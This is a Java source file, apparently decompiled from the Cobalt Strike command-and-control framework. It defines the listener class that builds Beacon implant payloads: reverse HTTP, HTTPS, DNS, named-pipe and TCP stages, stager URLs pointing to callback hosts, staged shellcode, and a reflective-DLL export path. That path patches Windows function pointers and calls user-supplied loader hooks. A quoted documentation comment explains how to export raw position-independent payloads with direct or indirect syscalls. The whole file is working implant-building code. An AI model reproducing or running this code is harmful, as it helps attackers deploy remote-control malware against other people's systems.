package common;

import aggressor.AggressorClient;
import aggressor.DataManager;
import aggressor.DataUtils;
import beacon.BeaconPayload;
import beacon.setup.BeaconDLL;
import c2profile.Profile;
import dialog.DialogUtils;
import pe.BeaconLoader;
import sleep.runtime.SleepUtils;
import stagers.Stagers;

import java.util.HashMap;
import java.util.Map;
import java.util.Stack;

public class ScListener {
    protected Map options;
    protected Profile c2profile;
    protected byte[] pubkey;
    protected ListenerConfig config;

    public ScListener(AggressorClient var1, Map var2) {
        this(var1.getData(), var2);
    }

    public ScListener(DataManager var1, Map var2) {
        this(DataUtils.getProfile(var1), DataUtils.getPublicKey(var1), var2);
    }

    public ScListener(Profile var1, byte[] var2, Map var3) {
        this.options = var3;
        this.c2profile = var1.getVariantProfile(this.getVariantName());
        this.pubkey = var2;
        this.config = new ListenerConfig(this.c2profile, this);
    }

    public static void devlog(DevLog.STORY var0, Class var1, String var2, String var3) {
        DevLog.log(var0, var1, var2, var3);
    }

    public byte[] getPublicKey() {
        return this.pubkey;
    }

    public String getVariantName() {
        return DialogUtils.string(this.options, "profile");
    }

    public String getHostHeader() {
        return DialogUtils.string(this.options, "althost");
    }

    public Profile getProfile() {
        return this.c2profile;
    }

    public String getName() {
        return DialogUtils.string(this.options, "name");
    }

    public String getPayload() {
        return DialogUtils.string(this.options, "payload");
    }

    public ListenerConfig getConfig() {
        return this.config;
    }

    public int getBindPort() {
        return !DialogUtils.isNumber(this.options, "bindto") ? this.getPort() : DialogUtils.number(this.options, "bindto");
    }

    public boolean isLocalHostOnly() {
        return DialogUtils.bool(this.options, "localonly");
    }

    public int getPort() {
        return DialogUtils.number(this.options, "port");
    }

    public String getStagerHost() {
        return DialogUtils.string(this.options, "host");
    }

    public String getCallbackHosts() {
        return DialogUtils.string(this.options, "beacons");
    }

    public String getCallbackHost() {
        String[] var1 = this.getCallbackHosts().split(",\\s*");
        return var1.length == 0 ? "" : var1[0];
    }

    public String getStrategy() {
        return DialogUtils.string(this.options, "strategy");
    }

    public void setStrategy(String var1) {
        this.options.put("strategy", var1);
    }

    public String getMaxRetryStrategy() {
        return DialogUtils.string(this.options, "maxretry", "none");
    }

    public String getProxyString() {
        return DialogUtils.string(this.options, "proxy");
    }

    public void setProxyString(String var1) {
        this.options.put("proxy", var1);
    }

    public String getDNSResolverString() {
        return DialogUtils.string(this.options, "dnsresolver");
    }

    public void setDNSResolverString(String var1) {
        this.options.put("dnsresolver", var1);
    }

    public String getPipeName() {
        return DialogUtils.string(this.options, "port");
    }

    public String getPipeName(String var1) {
        return "\\\\" + var1 + "\\pipe\\" + this.getPipeName();
    }

    public String getStagerURI(String arch) {
        String uri;
        if ("windows/beacon_http/reverse_http".equals(this.getPayload())) {
            uri = "x86".equals(arch) ? this.getConfig().getURI() : this.getConfig().getURI_X64();
            return "http://" + this.getStagerHost() + ":" + this.getPort() + uri;
        } else if ("windows/beacon_https/reverse_https".equals(this.getPayload())) {
            uri = "x86".equals(arch) ? this.getConfig().getURI() : this.getConfig().getURI_X64();
            return "https://" + this.getStagerHost() + ":" + this.getPort() + uri;
        } else if ("windows/foreign/reverse_http".equals(this.getPayload()) && "x86".equals(arch)) {
            uri = CommonUtils.MSFURI();
            return "http://" + this.getStagerHost() + ":" + this.getPort() + uri;
        } else if ("windows/foreign/reverse_https".equals(this.getPayload()) && "x86".equals(arch)) {
            uri = CommonUtils.MSFURI();
            return "https://" + this.getStagerHost() + ":" + this.getPort() + uri;
        } else {
            return "";
        }
    }

    public boolean isExternalC2() {
        return "<ExternalC2.Anonymous>".equals(this.getName());
    }

    public boolean hasStager() {
        return this.hasStager("x86");
    }

    public Map toMap() {
        return new HashMap(this.options);
    }

    public Map getC2Info(String var1) {
        HashMap hashMap = new HashMap();
        hashMap.put("bid", var1);
        hashMap.put("domains", this.getCallbackHosts());
        hashMap.put("port", String.valueOf(this.getPort()));
        Map map = CommonUtils.toMap("windows/beacon_dns/reverse_dns_txt", "dns", "windows/beacon_http/reverse_http", "http", "windows/beacon_https/reverse_https", "https");
        hashMap.put("proto", map.get(this.getPayload()));
        return hashMap;
    }

    public boolean isForeign() {
        if ("windows/foreign/reverse_http".equals(this.getPayload())) {
            return true;
        } else {
            return "windows/foreign/reverse_https".equals(this.getPayload());
        }
    }

    public boolean hasStager(String arch) {
        if ("windows/foreign/reverse_http".equals(this.getPayload())) {
            return "x86".equals(arch);
        } else if ("windows/foreign/reverse_https".equals(this.getPayload())) {
            return "x86".equals(arch);
        } else if ("windows/beacon_bind_pipe".equals(this.getPayload())) {
            return false;
        } else if ("windows/beacon_bind_tcp".equals(this.getPayload())) {
            return false;
        } else if ("windows/beacon_reverse_tcp".equals(this.getPayload())) {
            return false;
        } else if ("windows/beacon_extc2".equals(this.getPayload())) {
            return false;
        } else if (!"windows/beacon_dns/reverse_dns_txt".equals(this.getPayload())) {
            return !"windows/beacon_extc2".equals(this.getPayload()) && this.c2profile.option(".host_stage");
        } else {
            return this.c2profile.option(".host_stage") && "x86".equals(arch);
        }
    }

    public byte[] getPayloadStager(String var1) {
        return Stagers.shellcode(this, this.getPayload(), var1);
    }

    public BeaconDLL _getPayloadStager(String var1) {
        String var2 = "_getPayloadStager(arch)";
        devlog(DevLog.STORY.CS0216, this.getClass(), var2, "starting");
        BeaconDLL beaconDLL = new BeaconDLL();
        beaconDLL.fileName = "dont.know.dll";
        beaconDLL.originalDLL = this.getPayloadStager(var1);
        beaconDLL.peProcessedDLL = beaconDLL.originalDLL;
        return beaconDLL;
    }

    public byte[] getPayloadStagerLocal(int var1, String var2) {
        return Stagers.shellcodeBindTcp(this, var1, var2);
    }

    public byte[] getPayloadStagerPipe(String var1, String var2) {
        return Stagers.shellcodeBindPipe(this, var1, var2);
    }

    protected String getFile(String var1, String var2) {
        return "x86".equals(var2) ? "resources/" + var1 + ".dll" : "resources/" + var1 + ".x64.dll";
    }

    public byte[] export(String var1) {
        BeaconDLL beaconDLL = this.export(var1, 0, null);
        return beaconDLL.peProcessedDLL;
    }

    public byte[] exportLocal(AggressorClient aggressorClient, String var2, String var3) {
        return this.exportLocal(aggressorClient, var2, var3, 0);
    }

    /*
    https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics_aggressor-scripts/as-resources_functions.htm
    Exports a raw payload for a specific Cobalt Strike listener. Use this function when you plan to spawn this payload from another Beacon session. Cobalt Strike will generate a payload that embeds key function pointers, needed to bootstrap the agent, taken from the parent session's metadata.

    Arguments
        $1 - the parent Beacon session ID
        $2 - the listener name
        $3 - x86|x64 the architecture of the payload
        $4 - exit method: 'thread' (leave the thread when done) or 'process' (exit the process when done). Use 'thread' if injecting into an existing process.
        $5 - A string value for the system call method. Valid values are:
            None: Use the standard Windows API function.
            Direct: Use the Nt* version of the function.
            Indirect: Jump to the appropriate instruction within the Nt* version of the function.

    Returns
        A scalar containing position-independent code for the specified listener.

    Example
        $data = payload_local($bid, "my listener", "x86", "process", "None");
        $handle = openf(">out.bin");
        writeb($handle, $data);
        closef($handle);
     */
    public byte[] exportLocal(AggressorClient aggressorClient, String bid, String arch, int useThreadExit) {
        String step = "exportLocal(client,bid,arch,funk)";
        devlog(DevLog.STORY.CS0216, this.getClass(), step, "starting with " + bid + "/" + arch);

        BeaconDLL beaconDLL = this.export(arch, useThreadExit, aggressorClient);

        devlog(DevLog.STORY.CS0216, this.getClass(), step, "has hint?");

        if (!BeaconLoader.hasLoaderHint(aggressorClient, beaconDLL.peProcessedDLL, arch)) {
            devlog(DevLog.STORY.CS0216, this.getClass(), step, "no hint. calling beaconRDLLGenerate");
            return this.patchDllWithUDRL(beaconDLL, aggressorClient, arch);
        } else {
            devlog(DevLog.STORY.CS0216, this.getClass(), step, "have a BeaconEntry(session)?");
            BeaconEntry beaconEntry = DataUtils.getBeacon(aggressorClient.getData(), bid);
            if (beaconEntry != null && !beaconEntry.isEmpty()) {
                devlog(DevLog.STORY.CS0216, this.getClass(), step, "arch match?");
                if (!beaconEntry.arch().equals(arch)) {
                    devlog(DevLog.STORY.CS0216, this.getClass(), step, "arch mis-match. using peProcessedDLL.");
                    return beaconDLL.peProcessedDLL;
                } else {
                    int var8 = BeaconLoader.getLoaderHint(beaconDLL.peProcessedDLL, arch, "GetModuleHandleA");
                    int var9 = BeaconLoader.getLoaderHint(beaconDLL.peProcessedDLL, arch, "GetProcAddress");
                    byte[] var10 = beaconEntry.getFunctionHint("GetModuleHandleA");
                    byte[] var11 = beaconEntry.getFunctionHint("GetProcAddress");
                    System.arraycopy(var10, 0, beaconDLL.peProcessedDLL, var8, var10.length);
                    System.arraycopy(var11, 0, beaconDLL.peProcessedDLL, var9, var11.length);
                    return this.patchDllWithUDRL(beaconDLL, aggressorClient, bid, arch, useThreadExit, var10, var11);
                }
            } else {
                devlog(DevLog.STORY.CS0216, this.getClass(), step, "no BeaconEntry(session). using peProcessedDLL.");
                return beaconDLL.peProcessedDLL;
            }
        }
    }

    public byte[] export(AggressorClient aggressorClient, String arch) {
        return this.export(aggressorClient, arch, 0);
    }

    public byte[] export(AggressorClient aggressorClient, String arch, int useThreadExit) {
        String var4 = "export(client,arch,funk)";
        devlog(DevLog.STORY.CS0215, this.getClass(), var4, "starting with arch: " + arch);

        BeaconDLL beaconDLL = this.export(arch, useThreadExit, aggressorClient);

        return this.patchDllWithUDRL(beaconDLL, aggressorClient, arch);
    }

    public BeaconDLL export(String arch, int useThreadExit, AggressorClient aggressorClient) {
        String var4 = "export(arch,funk)";
        devlog(DevLog.STORY.CS0215, this.getClass(), var4, "starting with arch: " + arch + " Exporting Beacon Name: " + this.getName() + " Payload: " + this.getPayload());
        if ("windows/foreign/reverse_http".equals(this.getPayload())) {
            devlog(DevLog.STORY.CS0216_TEST, this.getClass(), var4, "foreign http payload stager?");
            return this._getPayloadStager(arch);
        } else if ("windows/foreign/reverse_https".equals(this.getPayload())) {
            devlog(DevLog.STORY.CS0216_TEST, this.getClass(), var4, "foreign https payload stager?");
            return this._getPayloadStager(arch);
        } else {
            BeaconPayload beaconPayload = new BeaconPayload(this, aggressorClient, arch, useThreadExit);
            if ("windows/beacon_http/reverse_http".equals(this.getPayload())) {
                return beaconPayload.exportBeaconStageHTTP(this.getPort(), this.getCallbackHosts(), false, false);
            } else if ("windows/beacon_https/reverse_https".equals(this.getPayload())) {
                return beaconPayload.exportBeaconStageHTTP(this.getPort(), this.getCallbackHosts(), false, true);
            } else if ("windows/beacon_dns/reverse_dns_txt".equals(this.getPayload())) {
                return beaconPayload.exportBeaconStageDNS(this.getPort(), this.getCallbackHosts(), true, false);
            } else if ("windows/beacon_bind_pipe".equals(this.getPayload()) && this.isExternalC2()) {
                return beaconPayload.exportExternalC2Stage();
            } else if ("windows/beacon_bind_pipe".equals(this.getPayload())) {
                return beaconPayload.exportSMBStage();
            } else if ("windows/beacon_bind_tcp".equals(this.getPayload())) {
                return beaconPayload.exportBindTCPStage();
            } else if ("windows/beacon_reverse_tcp".equals(this.getPayload())) {
                return beaconPayload.exportReverseTCPStage();
            } else {
                AssertUtils.TestFail("Unknown payload '" + this.getPayload() + "'");
                BeaconDLL beaconDLL = new BeaconDLL();
                beaconDLL.fileName = "unknown.beacon.dll";
                beaconDLL.originalDLL = new byte[0];
                beaconDLL.peProcessedDLL = new byte[0];
                return beaconDLL;
            }
        }
    }

    public int getCustomLoaderSizeKB(AggressorClient var1, String var2, String var3) {
        String step = "getCustomLoaderSizeKB";
        devlog(DevLog.STORY.CS0541, this.getClass(), step, "SCListener.getCustomLoaderSizeKB Arch: " + var3 + " File Name: " + var2);

        Stack stack = new Stack();
        stack.push(SleepUtils.getScalar(var3));
        stack.push(SleepUtils.getScalar(var2));
        String rdllSizeStr = var1.getScriptEngine().format("BEACON_RDLL_SIZE", stack);

        int rdllSize = 0;
        try {
            rdllSize = Integer.parseInt(rdllSizeStr);
        } catch (NumberFormatException var9) {
            CommonUtils.print_error("BEACON_RDLL_SIZE hook returned an unparsable size (" + rdllSizeStr + "). Valid values (in KB) are: 0, 5, 100");
        }

        switch (rdllSize) {
            case 0 -> {
                return rdllSize;
            }
            case 5, 100 -> {
                CommonUtils.print_info("BEACON_RDLL_SIZE hook returned size: " + rdllSize);
                return rdllSize;
            }
            default -> {
                CommonUtils.print_error("BEACON_RDLL_SIZE hook returned an invalid size (" + rdllSizeStr + "). Valid values (in KB) are: 0, 5, 100");
                return 0;
            }
        }
    }

    private byte[] patchDllWithUDRL(BeaconDLL beaconDLL, AggressorClient aggressorClient, String arch) {
        devlog(DevLog.STORY.CS0215, this.getClass(), "beaconRDLLGenerate(beaconDLL)", "preparing to call aggressor script BEACON_RDLL_GENERATE");
        devlog(DevLog.STORY.CS0216, this.getClass(), "beaconRDLLGenerate(beaconDLL)", "preparing to call aggressor script BEACON_RDLL_GENERATE");

        Stack stack = new Stack();
        stack.push(SleepUtils.getScalar(arch));
        if (beaconDLL.usesCustomLoaderSize()) {
            // customDLL is original beacon DLL by exportBeaconStageHTTP only patch settings without any modifications such as malleable PE handlers
            stack.push(SleepUtils.getScalar(beaconDLL.customDLL));
            stack.push(SleepUtils.getScalar(beaconDLL.customFileName));
        } else {
            stack.push(SleepUtils.getScalar(beaconDLL.originalDLL));
            stack.push(SleepUtils.getScalar(beaconDLL.fileName));
        }

        // use user defined reflective loader
        String beaconRDLLGenerate = aggressorClient.getScriptEngine().format("BEACON_RDLL_GENERATE", stack);
        if (beaconRDLLGenerate != null && beaconRDLLGenerate.length() > 0) {
            String fileName;
            if (beaconDLL.usesCustomLoaderSize()) {
                fileName = beaconDLL.customFileName;
            } else {
                fileName = beaconDLL.fileName;
            }

            CommonUtils.print_info("Using user modified reflective DLL! DLLName=" + fileName + " Arch=" + arch);

            if (DevLog.isEnabled()) {
                long originalChecksum;
                if (beaconDLL.usesCustomLoaderSize()) {
                    originalChecksum = DevLog.checksumByteArray(beaconDLL.customDLL);
                } else {
                    originalChecksum = DevLog.checksumByteArray(beaconDLL.originalDLL);
                }

                long updatedChecksum = DevLog.checksumByteArray(CommonUtils.toBytes(beaconRDLLGenerate));
                devlog(DevLog.STORY.CS0217, this.getClass(), "beaconRDLLGenerate(beaconDLL)", "File Name: " + fileName + " Original DLL Checksum: " + originalChecksum + " Updated DLL Checksum: " + updatedChecksum);
            }

            return CommonUtils.toBytes(beaconRDLLGenerate);
        } else {
            devlog(DevLog.STORY.CS0216, this.getClass(), "beaconRDLLGenerate(beaconDLL)", "Using standard reflective DLL!");
            return beaconDLL.peProcessedDLL;
        }
    }

    private byte[] patchDllWithUDRL(BeaconDLL beaconDLL, AggressorClient aggressorClient, String parentBid, String arch, int var5, byte[] var6, byte[] var7) {
        String var8 = "beaconRDLLGenerateLocal(beaconDLL)";
        devlog(DevLog.STORY.CS0215, this.getClass(), var8, "preparing to call aggressor script BEACON_RDLL_GENERATE_LOCAL");
        devlog(DevLog.STORY.CS0216, this.getClass(), var8, "preparing to call aggressor script BEACON_RDLL_GENERATE_LOCAL");

        Stack stack = new Stack();
        stack.push(SleepUtils.getScalar(var7));
        stack.push(SleepUtils.getScalar(var6));
        stack.push(SleepUtils.getScalar(parentBid));
        stack.push(SleepUtils.getScalar(arch));
        if (beaconDLL.usesCustomLoaderSize()) {
            stack.push(SleepUtils.getScalar(beaconDLL.customDLL));
            stack.push(SleepUtils.getScalar(beaconDLL.customFileName));
        } else {
            stack.push(SleepUtils.getScalar(beaconDLL.originalDLL));
            stack.push(SleepUtils.getScalar(beaconDLL.fileName));
        }

        String beaconRdllGenerateLocal = aggressorClient.getScriptEngine().format("BEACON_RDLL_GENERATE_LOCAL", stack);
        if (beaconRdllGenerateLocal != null && beaconRdllGenerateLocal.length() > 0) {
            String fileName = "";
            if (beaconDLL.usesCustomLoaderSize()) {
                fileName = beaconDLL.customFileName;
            } else {
                fileName = beaconDLL.fileName;
            }

            String var12 = "Using user modified reflective DLL (local)! DLLName=" + fileName + " Arch=" + arch + " BeaconID=" + parentBid;
            CommonUtils.print_info(var12);
            if (DevLog.isEnabled()) {
                long originalDllChecksum;
                if (beaconDLL.usesCustomLoaderSize()) {
                    originalDllChecksum = DevLog.checksumByteArray(beaconDLL.customDLL);
                } else {
                    originalDllChecksum = DevLog.checksumByteArray(beaconDLL.originalDLL);
                }

                long updatedDllChecksum = DevLog.checksumByteArray(CommonUtils.toBytes(beaconRdllGenerateLocal));
                devlog(DevLog.STORY.CS0217, this.getClass(), var8, "File Name: " + fileName + " Original DLL Checksum: " + originalDllChecksum + " Updated DLL Checksum: " + updatedDllChecksum);
            }

            return CommonUtils.toBytes(beaconRdllGenerateLocal);
        } else {
            devlog(DevLog.STORY.CS0216, this.getClass(), var8, "Using standard reflective DLL!");
            return beaconDLL.peProcessedDLL;
        }
    }

    public String toString() {
        if ("windows/beacon_bind_tcp".equals(this.getPayload())) {
            return this.isLocalHostOnly() ? this.getPayload() + " (127.0.0.1:" + this.getPort() + ")" : this.getPayload() + " (0.0.0.0:" + this.getPort() + ")";
        } else if ("windows/beacon_bind_pipe".equals(this.getPayload())) {
            return this.getPayload() + " (\\\\.\\pipe\\" + this.getPipeName() + ")";
        } else if ("windows/beacon_reverse_tcp".equals(this.getPayload())) {
            return this.getPayload() + " (" + this.getStagerHost() + ":" + this.getPort() + ")";
        } else {
            return this.isForeign() ? this.getPayload() + " (" + this.getStagerHost() + ":" + this.getPort() + ")" : this.getPayload() + " (" + this.getCallbackHost() + ":" + this.getPort() + ")";
        }
    }
}
